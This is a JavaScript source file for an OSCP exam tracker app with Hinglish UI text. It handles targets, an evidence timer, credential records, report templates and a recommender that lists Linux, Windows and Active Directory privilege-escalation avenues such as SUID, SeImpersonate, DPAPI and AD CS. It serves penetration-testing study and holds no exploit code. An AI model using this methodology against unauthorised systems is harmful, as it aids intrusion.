 $$('.target').forEach(el=>{const id=el.dataset.id,t=targets.find(x=>x.id===id);el.querySelector('.tRole').value=t.role;const sync=()=>{t.ip=el.querySelector('.tIP').value;t.host=el.querySelector('.tHost').value;t.role=el.querySelector('.tRole').value;t.notes=el.querySelector('.tNotes').value;el.querySelectorAll('.tNext').forEach(x=>t.next[+x.dataset.i]=x.value);el.querySelectorAll('.tCheck').forEach(x=>t.status[x.dataset.k]=x.checked);const c=el.querySelector('.tCreds').value;sessionSecrets[id]=c;t.creds=persistSecrets?c:'';t.updated=Date.now();saveTargets()};el.querySelectorAll('input,textarea,select').forEach(x=>x.onchange=sync);el.querySelector('.tCreds').oninput=()=>{sessionSecrets[id]=el.querySelector('.tCreds').value;if(persistSecrets){sessionOnlyTargetIds.delete(id);t.creds=sessionSecrets[id];clearTimeout(window.__oscpCredsDebounce);window.__oscpCredsDebounce=setTimeout(saveTargets,600)}};el.querySelector('.delTarget').onclick=()=>{const label=targetLabel(t);if(!confirm('Target delete karun: '+label+'? Pehle ek secret-free recovery snapshot banega.'))return;const snap=snapshotNow('target delete se pehle: '+label);window.__oscpLastDeletedTargetLabel=label;try{const ad=window.OSCP_AD_WINNING_STEPS;if(ad&&ad.getState){delete ad.getState()[id];if(ad.save)ad.save()}}catch(e){}try{window.OSCP_LINUX_STRATEGY?.clear?.(id);window.OSCP_WINDOWS_STRATEGY?.clear?.(id)}catch(e){}try{const bm=safeStoredRecord(STORE+'bankChecklist',{});let ch=false;Object.keys(bm).forEach(k=>{if(k.indexOf(id+'|')===0){delete bm[k];ch=true}});if(ch)safeStoreSet(STORE+'bankChecklist',JSON.stringify(bm))}catch(e){}try{const ct=safeStoredJSON(STORE+'credTested',{});const cids=new Set(credentials.filter(c=>c.sourceTarget===id).map(c=>c.id));let ch=false;Object.keys(ct).forEach(k=>{if(cids.has(k.split('|')[0])){delete ct[k];ch=true}});if(ch)safeStoreSet(STORE+'credTested',JSON.stringify(ct))}catch(e){}targets=targets.filter(x=>x.id!==id);delete sessionSecrets[id];if(activeTargetId===id)activeTargetId=targets[0]?.id||'';saveTargets();renderTargets();renderAllV7();toast('Target delete ho gaya — per-target strategy/bank/test state saaf kar diya. Recovery snapshot rakha hai'+(snap&&snap.at?' ('+new Date(snap.at).toLocaleTimeString()+')':''))};});}
$('#addTarget').onclick=()=>{targets.push(newTarget());saveTargets();renderTargets()};
/* Target export is bound later by the current secret-free export layer. */

function evidenceTimerPayload(){return{running:!!timer.running,started:+timer.started||0,elapsed:Math.max(0,+timer.elapsed||0),limitMinutes:evidenceTimerLimit(),targetKey:String(timer.targetKey||''),lastTick:+timer.lastTick||0}}
function saveEvidenceTimer(){safeStoreSet(STORE+'evidenceTimer',JSON.stringify(evidenceTimerPayload()))}
function refreshTimerTargets(){const s=$('#timerTarget');if(!s)return;const ids=targets.map(t=>t.id).join(',');if(ids===window.__oscpTimerTargetIds&&s.options.length)return;window.__oscpTimerTargetIds=ids;const old=timer.targetKey||s.value;s.innerHTML='<option value="">Target chuno</option>'+targets.map(t=>`<option value="${esc(t.id)}">${esc(t.ip||t.host||'unnamed')}</option>`).join('');s.value=[...s.options].some(o=>o.value===old)?old:'';
 /* #508: the timer's target was deleted — pause, preserving elapsed,
   instead of counting time for a target that no longer exists. */
 if(old&&!old.startsWith('surface:')&&![...s.options].some(o=>o.value===old)){
  if(timer.running){pauseEvidenceTimer();toast('Evidence timer pause ho gaya — target '+(window.__oscpLastDeletedTargetLabel||old)+' delete ho gaya tha.')}
  timer.targetKey='';
 }else timer.targetKey=s.value;
 if(old&&old!==timer.targetKey)saveEvidenceTimer()}
function evidenceTimerLimit(value=timer.limitMinutes){const n=Number(value);return Number.isFinite(n)?Math.min(120,Math.max(10,Math.round(n))):20}
function setEvidenceTimerLimit(value){const raw=Number(value),next=evidenceTimerLimit(value),wasPaused=!!timer.pausedAtLimit;timer.limitMinutes=next;timer.limitFired=false;timer.ackLimit=null;['rotateMinutes','simpleRotateMinutes'].forEach(id=>{const el=$('#'+id);if(el){el.value=timer.limitMinutes;el.defaultValue=el.value}});saveEvidenceTimer();updateTimer();if(Number.isFinite(raw)&&Math.round(raw)!==next)toast('Evidence limit clamp karke '+next+' min kar di (allowed 10–120).');else if(next<20)toast('Evidence limit 20-min park rule se kam hai — jaldi rotate karo.');else if(next>20)toast('Evidence limit 20-min park rule se zyada hai — Stuck timer phir bhi 20/90 enforce karega.');if(wasPaused&&timer.elapsed<next*60000)startEvidenceTimer()}
function evidenceTimerTargetLabel(){if(!timer.targetKey)return'';if(timer.targetKey.startsWith('surface:'))return timer.targetKey.slice(8);const t=targets.find(x=>x.id===timer.targetKey);return t?targetLabel(t):''}
function updateTimer(){
 /* #539: wall-clock sleep must not count as "time on hypothesis": any tick
   gap over 60 s shifts the start forward so only awake time accrues. */
 const nowMs=Date.now();
 const shift=oscpSleepShift(nowMs,timer.lastTick);if(timer.running&&shift){timer.started+=shift;saveEvidenceTimer();}
 timer.lastTick=nowMs;
 const ms=timer.elapsed+(timer.running?(nowMs-timer.started):0),sec=Math.floor(ms/1000),m=Math.floor(sec/60),s=sec%60,lim=evidenceTimerLimit()*60,pct=Math.min(100,sec/lim*100);
 /* #506: on first crossing the limit, interrupt like the stuck timer does
   and freeze the display at the limit instead of counting past it. */
 const over=pct>=100;
 if(over&&!timer.limitFired&&timer.ackLimit!==evidenceTimerLimit()){
  timer.limitFired=true;
  try{
   const log=safeStoredJSON(STORE+'evidenceTimerLog',[]);
   const next=Array.isArray(log)?[...log.slice(-19),{at:Date.now(),targetKey:timer.targetKey||'',limitMinutes:evidenceTimerLimit()}]:[{at:Date.now(),targetKey:timer.targetKey||'',limitMinutes:evidenceTimerLimit()}];
   safeStoreSet(STORE+'evidenceTimerLog',JSON.stringify(next));renderEvidenceTimerLog();
  }catch(e){}
  toast('Evidence limit aa gayi — rotate karo, jab tak naya evidence naam se na bata sako.');
  let banner=$('#evidenceLimitBanner');
  if(!banner){
   banner=document.createElement('div');banner.id='evidenceLimitBanner';banner.setAttribute('role','alert');
   banner.style.cssText='position:fixed;left:12px;right:12px;bottom:12px;z-index:90;padding:10px 14px;border:1px solid #a33;border-radius:10px;background:#3a1414;color:#ffd9d9;font-size:13px';
   const ack=document.createElement('button');ack.type='button';ack.className='btn';ack.style.marginLeft='10px';ack.textContent='Samajh gaya';
   ack.addEventListener('click',()=>{banner.hidden=true;timer.ackLimit=evidenceTimerLimit();timer.pausedAtLimit=false;startEvidenceTimer()});
   banner.append(document.createTextNode('Evidence limit aa gayi — rotate karo, jab tak naya evidence naam se na bata sako. Ye tab tak rahega jab tak acknowledge na karo.'),ack);
   document.body.appendChild(banner);
  }
  banner.hidden=false;
  /* R2-499: stop accruing at the limit until acknowledged / the limit is raised. */
  if(timer.running){timer.elapsed+=Date.now()-timer.started;timer.running=false;timer.started=0;clearInterval(timer.tick);timer.tick=null;timer.pausedAtLimit=true;saveEvidenceTimer();}
 }
 if(!over){timer.limitFired=false;timer.pausedAtLimit=false;timer.ackLimit=null;const b=$('#evidenceLimitBanner');if(b)b.hidden=true;}
 const display=timer.pausedAtLimit?String(evidenceTimerLimit()).padStart(2,'0')+':00':String(m).padStart(2,'0')+':'+String(s).padStart(2,'0'),label=evidenceTimerTargetLabel();
 const core=timer.pausedAtLimit?'LIMIT AA GAYI — rotate karo, jab tak naya evidence naam se na bata sako':timer.running?'Evidence clock chal raha hai':sec?'Pause hai — resume karo ya return condition record karo':'Ready — ek hypothesis test karte waqt start karo';
 /* #507: flag a limit above the 20-min park rule in the message itself. */
 const ruleNote=evidenceTimerLimit()>20?' · 20-min park rule se upar':'';
 const message=label?`${core}${ruleNote} · ${label}`:core+ruleNote;
 [['timerDisplay','timerMsg','timerBar'],['simpleTimerDisplay','simpleTimerMsg','simpleTimerBar']].forEach(([displayId,msgId,barId])=>{const d=$('#'+displayId),msg=$('#'+msgId),bar=$('#'+barId);if(d)d.textContent=display;if(msg)msg.textContent=message;if(bar){bar.style.width=pct+'%';bar.className='bar '+(pct>=100?'bad':pct>=80?'warn':'')}});
}
function evidenceTimerTargetLabelFor(k){if(!k)return'';if(String(k).startsWith('surface:'))return String(k).slice(8);const t=targets.find(x=>x.id===k);return t?targetLabel(t):String(k)}
function renderEvidenceTimerLog(){
 const card=$('#simpleTimerDisplay')?.closest('.card');if(!card)return;
 let list=$('#evidenceTimerLogList');
 if(!list){list=document.createElement('div');list.id='evidenceTimerLogList';list.className='tiny';const h=document.createElement('h3');h.textContent='Evidence limit log — aakhri 20 crossings';const ul=document.createElement('ul');ul.id='evidenceTimerLogItems';list.append(h,ul);card.appendChild(list)}
 const ul=$('#evidenceTimerLogItems');if(!ul)return;
 const log=safeStoredJSON(STORE+'evidenceTimerLog',[]),entries=Array.isArray(log)?log.slice(-20).reverse():[];
 ul.replaceChildren(...entries.map(e=>{const li=document.createElement('li');li.textContent=new Date(e.at).toLocaleString()+' · '+(evidenceTimerTargetLabelFor(e.targetKey)||'koi target nahi')+' · '+e.limitMinutes+' min limit';return li}));
 if(!entries.length)ul.replaceChildren(Object.assign(document.createElement('li'),{textContent:'Abhi koi evidence-limit crossing record nahi hui.'}));
}
function startEvidenceTimer(){if(timer.running)return;const sel=$('#timerTarget');if(sel)timer.targetKey=sel.value||timer.targetKey;timer.limitFired=false;timer.running=true;timer.started=Date.now();clearInterval(timer.tick);timer.tick=setInterval(updateTimer,500);saveEvidenceTimer();updateTimer()}
function pauseEvidenceTimer(){if(!timer.running)return;timer.elapsed+=Date.now()-timer.started;timer.running=false;timer.started=0;clearInterval(timer.tick);timer.tick=null;timer.limitFired=false;saveEvidenceTimer();updateTimer()}
function resetEvidenceTimer(){timer.running=false;clearInterval(timer.tick);timer.tick=null;timer.elapsed=0;timer.started=0;timer.limitFired=false;timer.pausedAtLimit=false;timer.ackLimit=null;saveEvidenceTimer();updateTimer()}
const __timerMissing=['timerDisplay','simpleTimerDisplay','timerMsg','simpleTimerMsg','timerBar','simpleTimerBar'].filter(id=>!document.getElementById(id));if(__timerMissing.length){console.warn('[OSCP] Missing timer elements at boot: '+__timerMissing.join(', '));window.__OSCP_TIMER_ELEMENTS_MISSING__=__timerMissing}
['timerStart','simpleTimerStart'].forEach(id=>{const el=$('#'+id);if(el)el.onclick=startEvidenceTimer});
['timerPause','simpleTimerPause'].forEach(id=>{const el=$('#'+id);if(el)el.onclick=pauseEvidenceTimer});
['timerReset','simpleTimerReset'].forEach(id=>{const el=$('#'+id);if(el)el.onclick=resetEvidenceTimer});
['rotateMinutes','simpleRotateMinutes'].forEach(id=>{const el=$('#'+id);if(el)el.onchange=()=>setEvidenceTimerLimit(el.value)});
const timerTargetSelect=$('#timerTarget');if(timerTargetSelect)timerTargetSelect.onchange=()=>{timer.targetKey=timerTargetSelect.value;saveEvidenceTimer();updateTimer()};
setEvidenceTimerLimit(timer.limitMinutes||20);refreshTimerTargets();if(timer.running){clearInterval(timer.tick);timer.tick=setInterval(updateTimer,500)}updateTimer();renderEvidenceTimerLog();

function renderPlaybooks(){ $('#playbooks').innerHTML=PLAYBOOKS.map(p=>`<div class="card span6 playbook"><div class="playhead"><span>${p.icon}</span>${esc(p.name)}</div><div class="muted">Kab: ${esc(p.signal)}</div><div class="flow">${p.flow.map((s,i)=>`${i?'<span class="arrow">→</span>':''}<span class="step">${esc(s)}</span>`).join('')}</div><div class="chips">${p.tags.map(t=>`<button class="chip click" type="button" data-pbtag="${esc(t)}">${esc(t)}</button>`).join('')}</div></div>`).join('');$$('[data-pbtag]').forEach(c=>c.onclick=()=>{$('#globalSearch').value=c.dataset.pbtag;switchView('searchView');renderSearch(c.dataset.pbtag)});}
function renderDecoder(q=''){q=normCore(q);const arr=DECODER.filter(x=>!q||normCore(x.join(' ')).includes(q));$('#decoderGrid').innerHTML=arr.map(x=>`<div class="decoder"><div class="obs">${esc(x[0])}</div><dl><dt>Matlab</dt><dd>${esc(x[1])}</dd><dt>Aage check karo</dt><dd>${esc(x[2])}</dd><dt>Ye mat karo</dt><dd>${esc(x[3])}</dd></dl><button class="chip click" type="button" data-dtag="${esc(x[4])}">${esc(x[4])}</button></div>`).join('');$$('[data-dtag]').forEach(c=>c.onclick=()=>{$('#globalSearch').value=c.dataset.dtag;switchView('searchView');renderSearch(c.dataset.dtag)});}
$('#decoderSearch').oninput=e=>renderDecoder(e.target.value);


const evidence=['Target IP/hostname record kiya','Exact vuln/misconfiguration record ki','Exact commands record kiye','Exploit modifications save kiye','Credentials + source record kiya','local.txt original location se liya','Local flag submit kiya','Local screenshot me proof + IP hai','PrivEsc reasoning record ki','root/SYSTEM confirm kiya','proof.txt original location se liya','Proof flag submit kiya','Proof screenshot me proof + IP hai','Pivot/routes record kiye','Steps bina yaad ke reproduce ho sakte hain'];
$('#evidenceChecks').innerHTML=evidence.map(x=>`<label><input type="checkbox"> ${esc(x)}</label>`).join('');
function makeEvidenceTemplate(){return `============================================================\nTARGET\n============================================================\nIP: ${settings.TARGET||'TARGET'}\nHOSTNAME:\nOS / ROLE:\nDOMAIN: ${settings.DOMAIN||''}\n\nENUMERATION\nTCP PORTS:\nUDP PORTS:\nHOSTNAMES / VHOSTS:\nEXACT VERSIONS:\nINTERNAL SERVICES:\n\nCREDENTIALS\nUSER:\nSECRET TYPE:\nSOURCE:\nVALIDATED ON:\nACCESS GAINED:\n\nFOOTHOLD\nVECTOR:\nPREREQUISITES VALIDATED:\nEXACT COMMANDS:\nINITIAL USER:\nLOCAL.TXT:\nSCREENSHOT:\n\nPRIVILEGE ESCALATION\nVECTOR:\nWHY IT WORKS:\nVALIDATION:\nEXPLOIT COMMANDS:\nROOT / SYSTEM CONFIRMED:\nPROOF.TXT:\nSCREENSHOT:\n\nPIVOT / LATERAL\nROUTES:\nTUNNEL:\nNEW HOSTS:\nNEW CREDS:\n\nNEXT 3 ACTIONS\n1.\n2.\n3.\n`}
function renderEvidenceTemplate(){$('#evidenceTemplate').textContent=makeEvidenceTemplate()}
$('#copyEvidence').onclick=async()=>{const ok=await copyText($('#evidenceTemplate').textContent);setCopyStatus($('#copyEvidence'),ok,'Evidence template copy ho gaya','Copy blocked — manually select karo');toast(ok?'Evidence template copy ho gaya':'Copy blocked — manually select karo')};

$('#collapseDetails').onclick=()=>$$('#referenceRoot details').forEach(d=>d.open=false);$('#expandDetails').onclick=()=>$$('#referenceRoot details').forEach(d=>d.open=true);
/* R1 #648 (2 Dec 2026): removed — the #themeBtn darkRef toggle and the
   injected .reference.darkRef fallback style. Both were vestigial: no CSS
   keys off body.themeLight or #referenceRoot.darkRef any more (Worker 1
   unified comfort.css to html[data-theme]), the button's handler was
   already overwritten by reference-reader.js at load, and the fallback's
   five rules are all covered by comfort's html[data-theme="dusk"]
   #referenceRoot rules at equal-or-higher specificity. CDP-verified
   identical computed styles in all 3 themes, screen + print. */


/* ===== V7 Operations Layer ===== */
window.__OSCP_CORE_STAGE__='v7';
const V7_SERVICES=['SMB','WINRM','RDP','SSH','MSSQL','LDAP','KERBEROS','WEB'];
const V7_MATRIX_STATES=['untested','valid','admin','failed','blocked','inconclusive']; /* #76: inconclusive = tested but the result could not be decided; still counts as debt */
const V7_SIGNALS=[
 ['web','Web surface mili','[WEB:ENUM]'],['creds','Credential mila','[CREDS:FANOUT]'],['linux-shell','Linux shell mila','[LINUX:TREE]'],['windows-shell','Windows shell mila','[WIN:TREE]'],['domain-creds','Domain credentials mile','[AD:FLOW]'],['sudo','sudo clue mila','[LINUX:SUDO]'],['suid','SUID/custom binary mila','[LINUX:SUID]'],['systemd','cron/systemd','[LINUX:SYSTEMD]'],['container','Docker/LXC/NFS','[LINUX:CONTAINER]'],['seimp','SeImpersonate','[WIN:SEIMPERSONATE]'],['service','Windows service clue','[WIN:SERVICE]'],['task','Scheduled task clue','[WIN:TASK]'],['dpapi','DPAPI/credential store clue','[WIN:DPAPI]'],['bloodhound','BloodHound edge mila','[AD:ACL]'],['adcs','AD CS clue mila','[AD:ADCS]'],['internal','Internal subnet/service mila','[PIVOT:FLOW]'],['local-proof','local.txt mil gaya','[EVIDENCE:PACKET]'],['proof','proof.txt mil gaya','[EVIDENCE:PACKET]']
];
const V7_EVIDENCE=[['enumRecorded','Enumeration record ki'],['footholdRecorded','Foothold/vector record kiya'],['commandsRecorded','Exact commands record kiye'],['localRead','local.txt original location par padha'],['localSubmitted','local flag submit kiya'],['localScreenshot','Local screenshot me proof + IP hai'],['privescRecorded','PrivEsc reasoning record ki'],['proofRead','proof.txt original location par padha'],['proofSubmitted','proof flag submit kiya'],['proofScreenshot','Proof screenshot me proof + IP hai'],['reproducible','Steps bina yaad ke reproduce ho sakte hain']];

let activeTargetId=safeStoreGet(STORE+'activeTarget','')||'';
let credentials=safeStoredArray(STORE+'credentials');
let sessionCredentialSecrets={};
let sessionOnlyCredIds=new Set(); // Roast #477 (2 Dec 2026): same as sessionOnlyTargetIds, for credential secrets; saveOps() must not re-persist them.
let favorites=safeStoredArray(STORE+'favorites');
let preflightData=safeStoredJSON(STORE+'preflight',null);
let reportDebounce=null;

function upgradeTarget(t){
 t=plainRecord(t)?t:{};
 t.status=plainRecord(t.status)?t.status:{};
 t.next=Array.isArray(t.next)?t.next.slice(0,3).map(v=>String(v??'')):['','',''];while(t.next.length<3)t.next.push('');
 t.signals=Array.isArray(t.signals)?t.signals.map(v=>String(v??'')).filter(Boolean):[];
 t.findings=Array.isArray(t.findings)?t.findings.filter(plainRecord):[];
 t.path=Array.isArray(t.path)?t.path.filter(plainRecord):[];
 t.evidence=plainRecord(t.evidence)?t.evidence:{};
 t.stage=typeof t.stage==='string'&&t.stage?t.stage:'enumeration';
 t.confidence=typeof t.confidence==='string'&&t.confidence?t.confidence:'unconfirmed';
 const reportDefaults={title:'',foothold:'',privesc:'',commands:'',screens:'',remediation:'',reviewNeeded:false,controlPanelObjectives:''};t.report=plainRecord(t.report)?{...reportDefaults,...t.report}:reportDefaults;
 t.notes=typeof t.notes==='string'?t.notes:String(t.notes??'');t.role=typeof t.role==='string'&&t.role?t.role:'unknown';
 t.ip=typeof t.ip==='string'?t.ip:String(t.ip??'');t.host=typeof t.host==='string'?t.host:String(t.host??'');
 t.creds=typeof t.creds==='string'?t.creds:'';return t;
}
targets=targets.map(upgradeTarget);
/* R2 #476 (3 Dec 2026): the v6 legacy migration block was deleted — state-migration.js (load position 05, before this core at 06) already migrates v6 state to v16 and removes the old keys, so this block could only fire for records it skipped. */
if(!activeTargetId&&targets.length)activeTargetId=targets[0].id;
targets.forEach(t=>{if(t.creds)sessionSecrets[t.id]=t.creds;if(!persistSecrets)t.creds=''});

function newTarget(){return upgradeTarget({id:crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random(),ip:'',host:'',role:'unknown',notes:'',next:['','',''],status:{},creds:'',updated:Date.now()})}
function saveTargets(){targets=targets.map(upgradeTarget);targets.forEach(t=>{if(t.stage==='complete'&&evidenceMissing(t).length)t.stage='in-progress'});const arr=targets.map(t=>({...t,creds:persistSecrets&&!sessionOnlyTargetIds.has(t.id)?(sessionSecrets[t.id]||t.creds||''):''}));safeStoreSet(STORE+'targets',JSON.stringify(arr));safeStoreSet(STORE+'activeTarget',activeTargetId||'');refreshTimerTargets();renderOpsSelectors();renderActiveSummary();renderSessionStats()}
function saveOps(){safeStoreSet(STORE+'favorites',JSON.stringify(favorites));const cleanCreds=credentials.map(c=>({...c,secret:persistSecrets&&!sessionOnlyCredIds.has(c.id)?(sessionCredentialSecrets[c.id]||c.secret||''):''}));safeStoreSet(STORE+'credentials',JSON.stringify(cleanCreds));if(preflightData)safeStoreSet(STORE+'preflight',JSON.stringify(preflightData));renderFavorites();renderSessionStats()}
credentials=credentials.filter(plainRecord).map(c=>({...c,checks:plainRecord(c.checks)?c.checks:{},scope:['domain','local','application'].includes(c.scope)?c.scope:'domain',secret:typeof c.secret==='string'?c.secret:'',user:typeof c.user==='string'?c.user:String(c.user??''),domain:typeof c.domain==='string'?c.domain:String(c.domain??'')}));
credentials.forEach(c=>{if(c.secret)sessionCredentialSecrets[c.id]=c.secret;if(!persistSecrets)c.secret=''});

function activeTarget(){return targets.find(t=>t.id===activeTargetId)||null}
function setActiveTarget(id){if(targets.some(t=>t.id===id)){activeTargetId=id;safeStoreSet(STORE+'activeTarget',id);renderOpsSelectors();renderWorkspace();renderGraph();renderReport();renderActiveSummary();renderCredentialMatrix();try{window.dispatchEvent(new CustomEvent('oscp:target-change',{detail:{id}}))}catch(_){}}}
function targetLabel(t){return t?(t.ip||t.host||'bina naam ka target'):'Koi target nahi'}
function confLabel(v){return({unconfirmed:'UNCONFIRMED',prereq:'PREREQ MET',high:'HIGH SIGNAL',exploited:'EXPLOITED',dead:'DEAD END'})[v]||v}
function confClass(v){return'conf-'+v}
function hasSignal(t,k){return(t.signals||[]).includes(k)}

function renderOpsSelectors(){const opts=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))} · ${esc(t.role)}</option>`).join('');['workspaceTarget','credTarget','graphTarget','reportTarget'].forEach(id=>{const s=$('#'+id);if(!s)return;const old=s.value||activeTargetId;s.innerHTML=opts||'<option value="">Koi target nahi</option>';s.value=targets.some(t=>t.id===old)?old:(activeTargetId||targets[0]?.id||'')});const src=$('#credSource');if(src)src.innerHTML='<option value="">source pata nahi</option>'+targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');const tabs=$('#workspaceTabs');if(tabs){tabs.innerHTML=targets.map(t=>`<button class="opsTab ${t.id===activeTargetId?'active':''}" data-wstab="${esc(t.id)}">${esc(targetLabel(t))}</button>`).join('');tabs.querySelectorAll('[data-wstab]').forEach(b=>b.onclick=()=>setActiveTarget(b.dataset.wstab))}}
['workspaceTarget','credTarget','graphTarget','reportTarget'].forEach(id=>{const s=$('#'+id);if(s)s.onchange=()=>setActiveTarget(s.value)});

function recommendActions(t){
 if(!t)return[];const a=[],add=(p,title,why,tag)=>{if(!a.some(x=>x.title===title))a.push({p,title,why,tag})};
 if(!t.status.tcp)add(1,'Full TCP enumeration poori karo','Adhoore service map par exploit hypothesis mat banao.','[SERVICE:UNKNOWN]');
 if(!t.status.udp)add(3,'Useful UDP services check karo','Useful UDP se SNMP/DNS aur doosri high-signal services mil sakti hain.','[PORT:161]');
 if((t.role==='web'||hasSignal(t,'web'))&&!t.status.web)add(1,'Web + vhost enumeration poori karo','Pehle sahi hostname/vhost, source, content, backups, auth aur parameters dekho.','[WEB:ENUM]');
 if(hasSignal(t,'creds')&&!t.status.creds)add(1,'Pehle classify karo, phir mile hue credentials validate karo','Pehle local vs domain vs application mark karo; sirf relevant services par sahi auth semantics se validate karo.','[CREDS:FANOUT]');
 if(hasSignal(t,'internal'))add(1,'Pivot route validate karo aur internal host enumerate karo','Pehle routing prove karo, phir naye host ko fresh target samjho.','[PIVOT:FLOW]');
 if(t.role==='dc'||t.role==='ad-member'||hasSignal(t,'domain-creds')){add(1,'AD flow chalao / phir se chalao','DC/DNS/time confirm karo → SMB/LDAP/Kerberos → graph → ACL/delegation/AD CS.','[AD:FLOW]');if(hasSignal(t,'bloodhound'))add(1,'Exact BloodHound edge validate karo','Graph edges hypothesis hain, jab tak precise permission/action confirm na ho.','[AD:ACL]');if(hasSignal(t,'adcs'))add(2,'AD CS prerequisites validate karo','Abuse se pehle vulnerable template/CA/effective rights confirm karo.','[AD:ADCS]')}
 if(t.status.foothold||hasSignal(t,'linux-shell')||hasSignal(t,'windows-shell')){
  if(t.role==='linux'||hasSignal(t,'linux-shell')){if(hasSignal(t,'sudo'))add(1,'sudo path validate karo','Exact command, args, env, controllable files aur GTFOBins/manual behavior confirm karo.','[LINUX:SUDO]');if(hasSignal(t,'suid'))add(1,'Privileged binary ko trace karo','file → strings → ldd/readelf → strace/ltrace → writable dependency.','[LINUX:SUID]');if(hasSignal(t,'systemd'))add(1,'Scheduled privileged execution validate karo','Writable dependency aur exact trigger/timing confirm karo.','[LINUX:SYSTEMD]');if(hasSignal(t,'container'))add(2,'Host-resource control validate karo','Sirf Docker/LXC/NFS hona privilege escalation nahi hai.','[LINUX:CONTAINER]');if(!hasSignal(t,'sudo')&&!hasSignal(t,'suid')&&!hasSignal(t,'systemd'))add(2,'Linux 60-second privesc tree chalao','sudo → SUID → caps → writable → cron/systemd → services → creds → kernel SABSE AAKHIR me.','[LINUX:TREE]')}
  if(t.role==='windows'||hasSignal(t,'windows-shell')){if(hasSignal(t,'seimp'))add(1,'SeImpersonate compatibility validate karo','Exact build + service context + zaroori RPC/service primitive chahiye.','[WIN:SEIMPERSONATE]');if(hasSignal(t,'service'))add(1,'Privileged service control validate karo','SYSTEM/high privilege + writable object + trigger/restart chahiye.','[WIN:SERVICE]');if(hasSignal(t,'task'))add(1,'Scheduled-task dependency validate karo','High-privileged task + writable target + trigger chahiye.','[WIN:TASK]');if(hasSignal(t,'dpapi'))add(2,'Credential-store context inspect karo','Dekho ki DPAPI/masterkey context se secret recover ho sakta hai ya nahi.','[WIN:DPAPI]');if(!hasSignal(t,'seimp')&&!hasSignal(t,'service')&&!hasSignal(t,'task'))add(2,'Windows post-shell workflow chalao','baseline → saved tool output → credentials → privileges → services/tasks → local listeners/apps → driver/kernel SABSE AAKHIR me.','[WIN:WORKFLOW]')}
 }
 if(t.status.foothold&&!t.status.local)add(1,'Local evidence abhi bank karo','local.txt original location se padho, IP+proof capture karo, submit karo, commands record karo.','[EVIDENCE:PACKET]');
 if(t.status.privesc&&!t.status.proof)add(1,'Proof evidence abhi bank karo','proof.txt original location se padho, IP+proof capture karo, submit karo, root/SYSTEM path record karo.','[EVIDENCE:PACKET]');
 if(a.length<3)add(3,'3-minute stuck reset karo','Facts vs assumptions list karo aur sirf agli teen evidence dene wali actions likho.','[STUCK:RESET]');
 return a.sort((x,y)=>x.p-y.p).slice(0,6)
}

function renderWorkspace(){
 const t=activeTarget(),empty=$('#workspaceEmpty'),body=$('#workspaceBody');if(!empty||!body)return;if(!t){empty.style.display='block';body.style.display='none';return}empty.style.display='none';body.style.display='block';
 $('#workspaceTarget').value=t.id;$('#wsRole').value=t.role;$('#wsStage').value=t.stage;$('#wsIP').value=t.ip||'';$('#wsHost').value=t.host||'';$('#wsConfidence').value=t.confidence;['wsIP','wsHost'].forEach(id=>{const el=$('#'+id);if(el)el.defaultValue=el.value});
 $('#signalGrid').innerHTML=V7_SIGNALS.map(([k,l,tag])=>`<button class="signal ${hasSignal(t,k)?'on':''}" data-sig="${k}" title="${esc(tag)}" aria-pressed="${hasSignal(t,k)}" aria-label="${esc(l)} signal ${hasSignal(t,k)?'on':'off'}">${esc(l)}</button>`).join('');
 $$('#signalGrid [data-sig]').forEach(b=>b.onclick=()=>{const k=b.dataset.sig;t.signals=hasSignal(t,k)?t.signals.filter(x=>x!==k):[...t.signals,k];t.updated=Date.now();saveTargets();renderWorkspace()});
 $('#nextActionEngine').innerHTML='<div class="tiny">Status ke hisaab se, samay: '+new Date().toLocaleTimeString()+'</div>'+recommendActions(t).map(r=>`<div class="rec p${r.p}"><div class="row" style="justify-content:space-between"><div><div class="recTitle">${esc(r.title)}</div><div class="recWhy">${esc(r.why)}</div></div><button class="btn" data-rectag="${esc(r.tag)}">${esc(r.tag)}</button></div></div>`).join('');
 $$('[data-rectag]').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.rectag;switchView('searchView');renderSearch(b.dataset.rectag)});
 $('#findingsList').innerHTML=t.findings.length?t.findings.map((f,i)=>`<div class="finding"><div><b>${esc(f.title)}</b><div class="tiny">${esc(f.tag||'')}</div></div><select class="findingConf" data-fi="${i}" aria-label="Confidence kis ke liye: ${esc(f.title)}"><option value="unconfirmed">UNCONFIRMED (confirm nahi)</option><option value="prereq">PREREQ MET (shart poori)</option><option value="high">HIGH SIGNAL</option><option value="exploited">EXPLOITED (ho gaya)</option><option value="dead">DEAD END (raasta band)</option></select><button class="btn bad delFinding" data-fi="${i}">×</button></div>`).join(''):'<div class="muted">Abhi koi finding record nahi hui.</div>';
 $$('.findingConf').forEach(s=>{s.value=t.findings[+s.dataset.fi].confidence||'unconfirmed';s.onchange=()=>{t.findings[+s.dataset.fi].confidence=s.value;saveTargets();renderWorkspace();renderGraph()}});
 $$('.delFinding').forEach(b=>b.onclick=()=>{t.findings.splice(+b.dataset.fi,1);saveTargets();renderWorkspace()});
 $$('.wsNext').forEach(x=>x.value=t.next[+x.dataset.i]||'');$('#wsNotes').value=t.notes||'';$$('.wsNext').forEach(x=>x.defaultValue=x.value);$('#wsNotes').defaultValue=$('#wsNotes').value;
 $('#pathList').innerHTML=t.path.length?t.path.map((p,i)=>`<div class="pathStep"><span class="chip">${esc(p.type)}</span><span>${esc(p.label)}</span><select class="pathResult" data-pi="${i}" aria-label="Result kis ke liye: ${esc(p.label)}"><option>observed</option><option>validated</option><option>success</option><option>dead-end</option></select><button class="btn bad delPath" data-pi="${i}">×</button></div>`).join(''):'<div class="muted">Abhi koi attack-path step nahi hai.</div>';
 $$('.pathResult').forEach(s=>{s.value=t.path[+s.dataset.pi].result||'observed';s.onchange=()=>{t.path[+s.dataset.pi].result=s.value;saveTargets();renderGraph()}});
 $$('.delPath').forEach(b=>b.onclick=()=>{t.path.splice(+b.dataset.pi,1);saveTargets();renderWorkspace();renderGraph()});
 renderGate($('#workspaceGate'),t);const missing=evidenceMissing(t);$('#gateSummary').textContent=missing.length?`${missing.length} claimed-objective evidence item(s) abhi bhi missing hain.`:'Claimed-objective evidence gate poora ho gaya.';
